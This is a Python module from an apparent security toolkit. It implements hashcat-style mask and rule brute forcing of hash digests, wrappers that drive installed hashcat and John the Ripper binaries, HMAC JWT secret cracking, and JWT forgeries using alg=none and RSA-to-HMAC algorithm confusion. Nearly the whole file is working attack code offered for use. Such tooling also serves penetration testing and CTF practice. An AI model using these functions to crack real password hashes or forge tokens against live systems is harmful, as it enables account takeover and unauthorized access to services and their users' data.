"""Hashcat-style brute force, external cracker wrappers and JWT attacks.

The pure-Python engine covers masks and a practical subset of hashcat rules.
For large jobs the module can hand off to an installed ``hashcat`` or ``john``
binary; both wrappers stay optional and raise :class:`MissingDependencyError`
when the tool is absent.  JWT helpers crack HMAC secrets and build the classic
``alg=none`` / algorithm-confusion forgeries.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import os
import shutil
import subprocess
import tempfile
from collections.abc import Callable, Iterable, Iterator, Mapping, Sequence
from pathlib import Path

from .errors import AttackNotApplicable, FermentanylError, MissingDependencyError
from .hashes import _check_candidate, _digest_hex
from .utils import to_bytes

__all__ = [
    "MASK_SETS",
    "apply_rule",
    "apply_rules",
    "find_hashcat",
    "find_john",
    "hashcat_crack",
    "hashcat_mode",
    "iter_mask",
    "john_crack",
    "john_format",
    "jwt_alg_confusion",
    "jwt_crack",
    "jwt_forge_none",
    "mask_attack",
    "mask_keyspace",
    "parse_mask",
    "rule_attack",
]

ProgressCallback = Callable[[int, int, float, float], None]

MASK_SETS: dict[str, bytes] = {
    "l": b"abcdefghijklmnopqrstuvwxyz",
    "u": b"ABCDEFGHIJKLMNOPQRSTUVWXYZ",
    "d": b"0123456789",
    "s": b"!\"#$%&'()*+,-./:;<=>?@[\\]^_`{|}~",
    "a": (
        b"abcdefghijklmnopqrstuvwxyz"
        b"ABCDEFGHIJKLMNOPQRSTUVWXYZ"
        b"0123456789"
        b"!\"#$%&'()*+,-./:;<=>?@[\\]^_`{|}~"
    ),
    "b": bytes(range(256)),
}
"""Hashes for the hashcat-style mask placeholders."""

_HASHCAT_MODES = {
    "md5": 0,
    "sha1": 100,
    "sha256": 1400,
    "sha512": 1700,
    "sha3-256": 17400,
    "sha3-512": 17600,
    "ntlm": 1000,
    "nt": 1000,
    "bcrypt": 3200,
    "pbkdf2-sha256": 10900,
}

_JOHN_FORMATS = {
    "md5": "raw-md5",
    "sha1": "raw-sha1",
    "sha256": "raw-sha256",
    "sha512": "raw-sha512",
    "ntlm": "nt",
    "nt": "nt",
    "bcrypt": "bcrypt",
}


def parse_mask(
    mask: str,
    custom_charsets: Mapping[str, bytes | str] | None = None,
) -> list[bytes]:
    """Split a hashcat mask into a list of per-position byte sets.

    Args:
        mask: Mask such as ``"?u?l?l?d?d"``.  ``??`` means a literal ``?``.
        custom_charsets: Extra ``"1"``/``"2"``/``"3"``/``"4"`` sets.

    Raises:
        ValueError: for an unknown placeholder or an empty charset.

    Example:
        >>> parse_mask("?dA")
        [b'0123456789', b'A']
    """
    custom = {
        str(key): to_bytes(value, encoding="utf-8")
        for key, value in (custom_charsets or {}).items()
    }
    positions: list[bytes] = []
    index = 0
    while index < len(mask):
        char = mask[index]
        if char != "?":
            positions.append(char.encode("utf-8"))
            index += 1
            continue
        if index + 1 >= len(mask):
            raise ValueError("mask ends with a dangling '?'")
        key = mask[index + 1]
        if key == "?":
            positions.append(b"?")
        else:
            charset = custom.get(key) if key in custom else MASK_SETS.get(key)
            if not charset:
                raise ValueError(f"unknown mask placeholder '?{key}'")
            positions.append(charset)
        index += 2
    if not positions:
        raise ValueError("mask must not be empty")
    return positions


def mask_keyspace(
    mask: str,
    custom_charsets: Mapping[str, bytes | str] | None = None,
) -> int:
    """Number of candidates a mask expands to.

    Example:
        >>> mask_keyspace("?d?d")
        100
    """
    total = 1
    for charset in parse_mask(mask, custom_charsets):
        total *= len(charset)
    return total


def _mask_word(index: int, positions: Sequence[bytes]) -> bytes:
    word = bytearray(len(positions))
    for position in range(len(positions) - 1, -1, -1):
        charset = positions[position]
        word[position] = charset[index % len(charset)]
        index //= len(charset)
    return bytes(word)


def iter_mask(
    mask: str,
    custom_charsets: Mapping[str, bytes | str] | None = None,
) -> Iterator[bytes]:
    """Yield every candidate for a mask in hashcat order.

    Example:
        >>> list(iter_mask("?d", {"1": "01"}))[:2]
        [b'0', b'1']
    """
    positions = parse_mask(mask, custom_charsets)
    for index in range(mask_keyspace(mask, custom_charsets)):
        yield _mask_word(index, positions)


def _mask_chunk(
    args: tuple[tuple[bytes, ...], int, int, str, str],
) -> bytes | None:
    positions, start, count, target, algorithm = args
    for index in range(start, start + count):
        word = _mask_word(index, positions)
        if _check_candidate(word, target, algorithm):
            return word
    return None


def _fingerprint(*parts: object) -> str:
    return hashlib.sha256("|".join(str(part) for part in parts).encode()).hexdigest()


def _load_checkpoint(path: Path, fingerprint: str) -> tuple[int, bytes | None]:
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, ValueError) as exc:
        raise ValueError(f"cannot read checkpoint {path}: {exc}") from exc
    if not isinstance(data, dict) or data.get("fingerprint") != fingerprint:
        raise ValueError("checkpoint does not match this attack")
    found = data.get("found")
    return int(data.get("next_index", 0)), bytes.fromhex(found) if found else None


def _save_checkpoint(
    path: Path, fingerprint: str, next_index: int, found: bytes | None
) -> None:
    payload = {
        "fingerprint": fingerprint,
        "next_index": next_index,
        "found": found.hex() if found is not None else None,
    }
    temporary = path.with_name(path.name + ".tmp")
    temporary.write_text(json.dumps(payload, sort_keys=True), encoding="utf-8")
    temporary.replace(path)


def _report_progress(
    progress: ProgressCallback | None,
    done: int,
    total: int,
    started: float,
) -> None:
    if progress is None:
        return
    import time

    elapsed = time.monotonic() - started
    remaining = (total - done) * (elapsed / done) if done else 0.0
    progress(done, total, elapsed, remaining)


def mask_attack(
    target: str | bytes,
    mask: str,
    *,
    algorithm: str = "sha256",
    custom_charsets: Mapping[str, bytes | str] | None = None,
    workers: int | None = None,
    chunk_size: int = 4096,
    progress: ProgressCallback | None = None,
    checkpoint_path: str | Path | None = None,
) -> bytes | None:
    """Crack a digest with a hashcat-style mask.

    The sequential path supports progress and resumable checkpoints; the
    parallel path splits the keyspace into chunks and returns the first match.

    Example:
        >>> mask_attack(hashlib.sha256(b"7").hexdigest(), "?d", workers=1)
        b'7'
    """
    target_hex = _digest_hex(target, algorithm)
    try:
        hashlib.new(algorithm)
    except ValueError as exc:
        raise ValueError(f"unknown hash algorithm: {algorithm}") from exc
    if chunk_size <= 0:
        raise ValueError("chunk_size must be positive")
    positions = parse_mask(mask, custom_charsets)
    total = 1
    for charset in positions:
        total *= len(charset)

    path = Path(checkpoint_path) if checkpoint_path is not None else None
    fingerprint = _fingerprint("mask", mask, algorithm, target_hex, custom_charsets)
    start = 0
    if path is not None and path.exists():
        start, found = _load_checkpoint(path, fingerprint)
        if found is not None:
            return found

    if workers is not None and workers > 1 and progress is None and path is None:
        batches = [
            (
                tuple(positions),
                first,
                min(chunk_size, total - first),
                target_hex,
                algorithm,
            )
            for first in range(start, total, chunk_size)
        ]
        from .backends import map_parallel

        for found in map_parallel(_mask_chunk, batches, workers=workers):
            if found is not None:
                return found
        return None

    import time

    started = time.monotonic()
    index = start
    while index < total:
        stop = min(index + chunk_size, total)
        found = _mask_chunk(
            (tuple(positions), index, stop - index, target_hex, algorithm)
        )
        if found is not None:
            if path is not None:
                _save_checkpoint(path, fingerprint, stop, found)
            return found
        index = stop
        if path is not None:
            _save_checkpoint(path, fingerprint, index, None)
        _report_progress(progress, index, total, started)
    return None


def apply_rule(word: bytes | str, rule: str) -> bytes:
    """Apply one hashcat-style rule to a word.

    Supported operations are ``:``, ``l``, ``u``, ``c``, ``C``, ``t``, ``r``,
    ``d``, ``f``, ``q``, ``sXY``, ``^X``, ``$X`` and ``pN``.

    Example:
        >>> apply_rule(b"abc", "u$1")
        b'ABC1'
    """
    value = to_bytes(word)
    index = 0
    while index < len(rule):
        operation = rule[index]
        index += 1
        if operation == ":":
            continue
        if operation == "l":
            value = value.lower()
        elif operation == "u":
            value = value.upper()
        elif operation == "c":
            value = value[:1].upper() + value[1:].lower()
        elif operation == "C":
            value = value[:1].upper() + value[1:]
        elif operation == "t":
            value = bytes(
                byte + 32
                if 65 <= byte <= 90
                else byte - 32
                if 97 <= byte <= 122
                else byte
                for byte in value
            )
        elif operation == "r":
            value = value[::-1]
        elif operation == "d":
            value = value + value
        elif operation == "f":
            value = value + value[::-1]
        elif operation == "q":
            value = b"".join(bytes((byte, byte)) for byte in value)
        elif operation == "s":
            if index + 1 >= len(rule):
                raise ValueError("rule 's' needs two characters")
            old, new = rule[index].encode(), rule[index + 1].encode()
            index += 2
            value = value.replace(old, new)
        elif operation in ("^", "$"):
            if index >= len(rule):
                raise ValueError(f"rule {operation!r} needs a character")
            char = rule[index].encode()
            index += 1
            value = char + value if operation == "^" else value + char
        elif operation == "p":
            count = 2
            if index < len(rule) and rule[index].isdigit():
                count = int(rule[index])
                index += 1
            value = value * count
        else:
            raise ValueError(f"unsupported rule operation {operation!r}")
    return value


def apply_rules(word: bytes | str, rules: Iterable[str]) -> list[bytes]:
    """Apply several rules to one word, preserving order.

    Example:
        >>> apply_rules(b"ab", ["u", "r"])
        [b'AB', b'ba']
    """
    return [apply_rule(word, rule) for rule in rules]


def _rule_chunk(
    args: tuple[tuple[bytes, ...], tuple[str, ...], int, int, str, str],
) -> bytes | None:
    words, rules, start, count, target, algorithm = args
    rule_count = len(rules)
    for index in range(start, start + count):
        word = words[index // rule_count]
        rule = rules[index % rule_count]
        candidate = apply_rule(word, rule)
        if _check_candidate(candidate, target, algorithm):
            return candidate
    return None


def _read_wordlist(
    wordlist: str | os.PathLike[str] | Iterable[bytes | str],
    encoding: str,
) -> list[bytes]:
    if isinstance(wordlist, str | os.PathLike):
        path = Path(wordlist)
        return [line.rstrip(b"\r\n") for line in path.read_bytes().splitlines()]
    return [to_bytes(word, encoding=encoding) for word in wordlist]


def rule_attack(
    target: str | bytes,
    wordlist: str | os.PathLike[str] | Iterable[bytes | str],
    rules: Iterable[str],
    *,
    algorithm: str = "sha256",
    workers: int | None = None,
    chunk_size: int = 4096,
    encoding: str = "utf-8",
) -> bytes | None:
    """Apply hashcat-style rules to a wordlist and check each result.

    Example:
        >>> target = hashlib.sha256(b"ABC1").hexdigest()
        >>> rule_attack(target, [b"abc"], ["u$1"], workers=1)
        b'ABC1'
    """
    target_hex = _digest_hex(target, algorithm)
    try:
        hashlib.new(algorithm)
    except ValueError as exc:
        raise ValueError(f"unknown hash algorithm: {algorithm}") from exc
    if chunk_size <= 0:
        raise ValueError("chunk_size must be positive")
    rule_list = tuple(str(rule) for rule in rules)
    if not rule_list:
        raise ValueError("at least one rule is required")
    words = tuple(_read_wordlist(wordlist, encoding))
    if not words:
        return None
    total = len(words) * len(rule_list)
    if workers is None or workers <= 1 or total < 4096:
        return _rule_chunk((words, rule_list, 0, total, target_hex, algorithm))
    batches = [
        (words, rule_list, first, min(chunk_size, total - first), target_hex, algorithm)
        for first in range(0, total, chunk_size)
    ]
    from .backends import map_parallel

    for found in map_parallel(_rule_chunk, batches, workers=workers):
        if found is not None:
            return found
    return None


def hashcat_mode(algorithm: str) -> int:
    """Map a hash algorithm name to a hashcat ``-m`` mode.

    Example:
        >>> hashcat_mode("sha256")
        1400
    """
    try:
        return _HASHCAT_MODES[algorithm.lower()]
    except KeyError as exc:
        raise ValueError(f"no hashcat mode known for {algorithm!r}") from exc


def john_format(algorithm: str) -> str:
    """Map a hash algorithm name to a John the Ripper ``--format``.

    Example:
        >>> john_format("sha256")
        'raw-sha256'
    """
    try:
        return _JOHN_FORMATS[algorithm.lower()]
    except KeyError as exc:
        raise ValueError(f"no John format known for {algorithm!r}") from exc


def _find_binary(name: str, env: str, binary: str | None) -> str | None:
    if binary is not None:
        return binary
    override = os.environ.get(env)
    if override:
        return override
    return shutil.which(name)


def find_hashcat(*, binary: str | None = None) -> str | None:
    """Locate ``hashcat`` on ``PATH`` (or via ``$HASHCAT``).

    Example:
        >>> isinstance(find_hashcat(), (str, type(None)))
        True
    """
    return _find_binary("hashcat", "HASHCAT", binary)


def find_john(*, binary: str | None = None) -> str | None:
    """Locate ``john`` on ``PATH`` (or via ``$JOHN``).

    Example:
        >>> isinstance(find_john(), (str, type(None)))
        True
    """
    return _find_binary("john", "JOHN", binary)


def _require_binary(path: str | None, name: str) -> str:
    if path is None:
        raise MissingDependencyError(
            f"{name} is not installed; install it and put it on PATH, "
            "or pass binary= explicitly"
        )
    return path


def _run_command(
    command: Sequence[str], timeout: float | None
) -> subprocess.CompletedProcess:
    try:
        return subprocess.run(
            list(command),
            capture_output=True,
            text=True,
            timeout=timeout,
            check=False,
        )
    except FileNotFoundError as exc:
        raise MissingDependencyError(f"could not execute {command[0]!r}") from exc


def hashcat_crack(
    target: str,
    *,
    wordlist: str | os.PathLike[str] | None = None,
    mask: str | None = None,
    mode: int | None = None,
    algorithm: str | None = None,
    binary: str | None = None,
    timeout: float | None = None,
    extra_args: Sequence[str] = (),
) -> bytes | None:
    """Crack a digest with an installed hashcat binary.

    Exactly one of ``wordlist`` or ``mask`` must be supplied.  The wrapper uses
    an isolated potfile/outfile and never invokes a shell.

    Raises:
        MissingDependencyError: if hashcat cannot be found.
        ValueError: for invalid argument combinations.
        FermentanylError: if hashcat reports an execution error.
    """
    if (wordlist is None) == (mask is None):
        raise ValueError("provide exactly one of wordlist= or mask=")
    if mode is None:
        if algorithm is None:
            raise ValueError("provide mode= or algorithm=")
        mode = hashcat_mode(algorithm)
    path = _require_binary(find_hashcat(binary=binary), "hashcat")
    with tempfile.TemporaryDirectory(prefix="fermentanyl-hashcat-") as directory:
        potfile = Path(directory) / "hashcat.potfile"
        outfile = Path(directory) / "hashcat.out"
        attack = "0" if wordlist is not None else "3"
        command = [
            path,
            "-m",
            str(mode),
            "-a",
            attack,
            "--potfile-path",
            str(potfile),
            "-o",
            str(outfile),
            "--quiet",
            *extra_args,
            target,
            str(wordlist) if wordlist is not None else mask or "",
        ]
        result = _run_command(command, timeout)
        if outfile.exists():
            for line in outfile.read_text(
                encoding="utf-8", errors="replace"
            ).splitlines():
                if ":" in line:
                    return line.rsplit(":", 1)[1].encode()
        for line in result.stdout.splitlines():
            if ":" in line:
                return line.rsplit(":", 1)[1].encode()
        if result.returncode not in (0, 1):
            detail = result.stderr.strip()
            raise FermentanylError(
                f"hashcat failed with status {result.returncode}: {detail}"
            )
    return None


def john_crack(
    target: str,
    *,
    wordlist: str | os.PathLike[str],
    format: str | None = None,
    algorithm: str | None = None,
    binary: str | None = None,
    timeout: float | None = None,
    extra_args: Sequence[str] = (),
) -> bytes | None:
    """Crack a digest with an installed John the Ripper binary."""
    if format is None:
        if algorithm is None:
            raise ValueError("provide format= or algorithm=")
        format = john_format(algorithm)
    path = _require_binary(find_john(binary=binary), "john")
    with tempfile.TemporaryDirectory(prefix="fermentanyl-john-") as directory:
        potfile = Path(directory) / "john.pot"
        command = [
            path,
            f"--format={format}",
            f"--wordlist={wordlist}",
            f"--pot={potfile}",
            *extra_args,
            target,
        ]
        result = _run_command(command, timeout)
        show = _run_command([path, "--show", f"--pot={potfile}", target], timeout)
        for line in show.stdout.splitlines():
            if ":" in line and not line.startswith("0 "):
                plain = line.rsplit(":", 1)[1]
                if plain:
                    return plain.encode()
        if result.returncode not in (0, 1):
            raise FermentanylError(
                f"john failed with status {result.returncode}: {result.stderr.strip()}"
            )
    return None


def _b64url_decode(value: str) -> bytes:
    padding = "=" * (-len(value) % 4)
    return base64.urlsafe_b64decode(value + padding)


def _b64url_encode(value: bytes) -> str:
    return base64.urlsafe_b64encode(value).rstrip(b"=").decode("ascii")


def _jwt_parts(token: str) -> tuple[dict, bytes, bytes, bytes]:
    pieces = token.split(".")
    if len(pieces) != 3:
        raise ValueError("a JWT must have three dot-separated parts")
    try:
        header = json.loads(_b64url_decode(pieces[0]))
        payload = _b64url_decode(pieces[1])
        signature = _b64url_decode(pieces[2])
    except (ValueError, json.JSONDecodeError) as exc:
        raise ValueError(f"invalid JWT encoding: {exc}") from exc
    if not isinstance(header, dict):
        raise ValueError("JWT header must be a JSON object")
    signing_input = f"{pieces[0]}.{pieces[1]}".encode("ascii")
    return header, payload, signature, signing_input


def _jwt_matches(
    secret: bytes,
    signing_input: bytes,
    signature: bytes,
    hash_name: str,
) -> bool:
    candidate = hmac.new(secret, signing_input, hash_name).digest()
    return hmac.compare_digest(candidate, signature)


def _jwt_word_chunk(
    args: tuple[tuple[bytes, ...], bytes, bytes, str, int, int],
) -> bytes | None:
    words, signing_input, signature, hash_name, start, count = args
    for index in range(start, start + count):
        if _jwt_matches(words[index], signing_input, signature, hash_name):
            return words[index]
    return None


def _jwt_mask_chunk(
    args: tuple[tuple[bytes, ...], bytes, bytes, str, int, int],
) -> bytes | None:
    positions, signing_input, signature, hash_name, start, count = args
    for index in range(start, start + count):
        word = _mask_word(index, positions)
        if _jwt_matches(word, signing_input, signature, hash_name):
            return word
    return None


def jwt_crack(
    token: str,
    *,
    wordlist: str | os.PathLike[str] | Iterable[bytes | str] | None = None,
    mask: str | None = None,
    algorithm: str | None = None,
    workers: int | None = None,
    chunk_size: int = 4096,
) -> bytes | None:
    """Crack an HMAC-signed JWT secret from a wordlist or a mask.

    Example:
        >>> import hmac
        >>> secret = b"secret"
        >>> header = "eyJhbGciOiJIUzI1NiJ9"
        >>> payload = "eyJhIjoxfQ"
        >>> sig = hmac.new(secret, f"{header}.{payload}".encode(), "sha256").digest()
        >>> token = f"{header}.{payload}.{_b64url_encode(sig)}"
        >>> jwt_crack(token, wordlist=[b"nope", secret], workers=1)
        b'secret'
    """
    header, _payload, signature, signing_input = _jwt_parts(token)
    declared = str(header.get("alg", ""))
    hash_name = algorithm or {
        "HS256": "sha256",
        "HS384": "sha384",
        "HS512": "sha512",
    }.get(declared, "")
    if not hash_name:
        raise AttackNotApplicable(f"JWT algorithm {declared!r} is not HMAC")
    if (wordlist is None) == (mask is None):
        raise ValueError("provide exactly one of wordlist= or mask=")
    if chunk_size <= 0:
        raise ValueError("chunk_size must be positive")
    if wordlist is not None:
        words = tuple(_read_wordlist(wordlist, "utf-8"))
        total = len(words)
        batches = [
            (
                words,
                signing_input,
                signature,
                hash_name,
                first,
                min(chunk_size, total - first),
            )
            for first in range(0, total, chunk_size)
        ]
        finder = _jwt_word_chunk
    else:
        positions = tuple(parse_mask(mask or ""))
        total = 1
        for charset in positions:
            total *= len(charset)
        batches = [
            (
                positions,
                signing_input,
                signature,
                hash_name,
                first,
                min(chunk_size, total - first),
            )
            for first in range(0, total, chunk_size)
        ]
        finder = _jwt_mask_chunk
    if workers is not None and workers > 1 and len(batches) > 1:
        from .backends import map_parallel

        for found in map_parallel(finder, batches, workers=workers):
            if found is not None:
                return found
        return None
    for batch in batches:
        found = finder(batch)
        if found is not None:
            return found
    return None


def jwt_forge_none(token: str, *, claims: Mapping[str, object] | None = None) -> str:
    """Rewrite a JWT with ``alg=none`` and an empty signature.

    Example:
        >>> jwt_forge_none("eyJhbGciOiJIUzI1NiJ9.eyJhIjoxfQ.sig").endswith(".")
        True
    """
    header, payload, _signature, _signing_input = _jwt_parts(token)
    header = dict(header)
    header["alg"] = "none"
    if claims is not None:
        payload = json.dumps(claims, separators=(",", ":")).encode()
    return (
        f"{_b64url_encode(json.dumps(header, separators=(',', ':')).encode())}."
        f"{_b64url_encode(payload)}."
    )


def jwt_alg_confusion(
    token: str,
    public_key: bytes | str,
    *,
    algorithm: str = "HS256",
) -> str:
    """Sign a JWT with a public key used as the HMAC secret.

    This is the classic algorithm-confusion forgery: a server that accepts
    ``HS256`` tokens and loads the key as a PEM public key will verify the
    attacker's HMAC instead of an RSA signature.

    Example:
        >>> token = "eyJhbGciOiJSUzI1NiJ9.eyJhIjoxfQ.c2ln"
        >>> jwt_alg_confusion(token, b"pem").count(".") == 2
        True
    """
    header, _payload, _signature, _signing_input = _jwt_parts(token)
    pieces = token.split(".")
    header = dict(header)
    header["alg"] = algorithm
    encoded_header = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    signing_input = f"{encoded_header}.{pieces[1]}".encode("ascii")
    hash_name = {"HS256": "sha256", "HS384": "sha384", "HS512": "sha512"}[algorithm]
    signature = hmac.new(to_bytes(public_key), signing_input, hash_name).digest()
    return f"{encoded_header}.{pieces[1]}.{_b64url_encode(signature)}"
